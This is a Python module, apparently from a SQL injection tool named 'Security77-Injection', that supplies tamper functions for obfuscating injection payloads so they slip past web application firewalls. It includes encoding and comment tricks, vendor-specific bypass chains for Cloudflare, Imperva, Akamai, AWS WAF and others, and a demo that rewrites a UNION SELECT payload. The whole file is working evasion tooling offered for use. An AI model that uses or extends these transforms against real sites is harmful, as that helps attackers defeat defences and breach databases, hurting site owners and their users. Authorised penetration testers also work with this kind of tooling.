#!/usr/bin/env python3
"""
tamper.py  --  WAF-bypass transforms for Security77-Injection.

Each tamper is a function f(payload:str) -> str. Register it in TAMPERS.
Use from the engine with --tamper name1,name2 (applied left-to-right).
These mirror the classic sqlmap tamper ideas + psqli-pro's inline-comment style.
Edit / add your own freely.
"""
import random
import re

def space2comment(p):
    """Replace spaces with /**/"""
    return p.replace(" ", "/**/")

def space2plus(p):
    """Replace spaces with + (URL space)"""
    return p.replace(" ", "+")

def space2mysqldash(p):
    """Replace spaces with a MySQL dash-comment + newline"""
    return p.replace(" ", "--%0A")

def space2hash(p):
    """psqli-pro style: spaces -> MySQL '#' comment + newline"""
    return p.replace(" ", "%23%0A")

def randomcase(p):
    """Randomize case of alpha chars (skips inside 0x.. hex blobs loosely)"""
    out = []
    for c in p:
        out.append(c.upper() if random.random() > 0.5 else c.lower())
    return "".join(out)

def uppercase(p):
    return p.upper()

def lowercase(p):
    return p.lower()

def versionedcomment(p):
    """Wrap SQL keywords in MySQL versioned comments /*!50000KEYWORD*/ (psqli-pro trick)."""
    kw = ["UNION", "SELECT", "FROM", "WHERE", "AND", "OR", "GROUP", "BY",
          "ORDER", "CONCAT", "SLEEP", "COUNT", "DATABASE", "LIMIT", "HAVING"]
    def repl(m):
        return "/*!50000%s*/" % m.group(0)
    for k in kw:
        p = re.sub(r"(?i)\b%s\b" % k, repl, p)
    return p

def inlinecomment(p):
    """Insert inline comments inside keywords: UNION -> UN/**/ION style spacing."""
    return p.replace(" ", "/**_**/")

def charencode(p):
    """URL-encode every character (percent-encoding)."""
    return "".join("%%%02X" % ord(c) if ord(c) < 128 else c for c in p)

def charunicodeencode(p):
    """%u00XX unicode encode (ASP/IIS)."""
    return "".join("%%u%04X" % ord(c) if c.isalnum() is False else c for c in p)

def equaltolike(p):
    """Replace = with LIKE"""
    return re.sub(r"\s*=\s*", " LIKE ", p)

def greatest(p):
    """Replace > with GREATEST-based comparison hint (kept simple)."""
    return p.replace(">", " GREATEST ")

def apostrophemask(p):
    """Replace ' with UTF-8 fullwidth apostrophe (%EF%BC%87)."""
    return p.replace("'", "%EF%BC%87")

def doubleencode(p):
    """Double URL-encode."""
    once = "".join("%%%02X" % ord(c) for c in p)
    return once.replace("%", "%25")

def space2randomblank(p):
    """Replace spaces with a random benign whitespace char."""
    blanks = ["%09", "%0A", "%0C", "%0D", "%0B"]
    return "".join(random.choice(blanks) if c == " " else c for c in p)

def between(p):
    """Replace = with ' BETWEEN x AND x ' loosely and > with NOT BETWEEN."""
    return re.sub(r"\s*=\s*", " BETWEEN ", p)

def nullchar(p):
    """Prepend a benign null-ish percent marker (some filters mishandle)."""
    return "%00" + p

TAMPERS = {
    "space2comment": space2comment,
    "space2plus": space2plus,
    "space2mysqldash": space2mysqldash,
    "space2hash": space2hash,
    "space2randomblank": space2randomblank,
    "randomcase": randomcase,
    "uppercase": uppercase,
    "lowercase": lowercase,
    "versionedcomment": versionedcomment,
    "inlinecomment": inlinecomment,
    "charencode": charencode,
    "charunicodeencode": charunicodeencode,
    "equaltolike": equaltolike,
    "greatest": greatest,
    "apostrophemask": apostrophemask,
    "doubleencode": doubleencode,
    "between": between,
    "nullchar": nullchar,
}

# Suggested tamper chains per WAF vendor (best-effort heuristics).
WAF_TAMPER_HINTS = {
    "Cloudflare": ["space2comment", "randomcase", "versionedcomment"],
    "ModSecurity": ["space2comment", "versionedcomment", "randomcase"],
    "Imperva Incapsula": ["space2randomblank", "charencode", "randomcase"],
    "F5 BIG-IP ASM": ["space2comment", "randomcase"],
    "Akamai": ["space2randomblank", "randomcase"],
    "AWS WAF / CloudFront": ["space2comment", "randomcase"],
    "Sucuri CloudProxy": ["space2comment", "versionedcomment"],
    "_default": ["space2comment", "randomcase"],
}

def apply_chain(payload, names):
    """Apply a comma list / list of tamper names left-to-right."""
    if isinstance(names, str):
        names = [n.strip() for n in names.split(",") if n.strip()]
    for n in names:
        fn = TAMPERS.get(n)
        if fn:
            payload = fn(payload)
    return payload

if __name__ == "__main__":
    import sys
    sample = "UNION ALL SELECT NULL,version(),NULL-- -"
    chain = sys.argv[1] if len(sys.argv) > 1 else "space2comment,randomcase"
    print("original :", sample)
    print("tampered :", apply_chain(sample, chain))
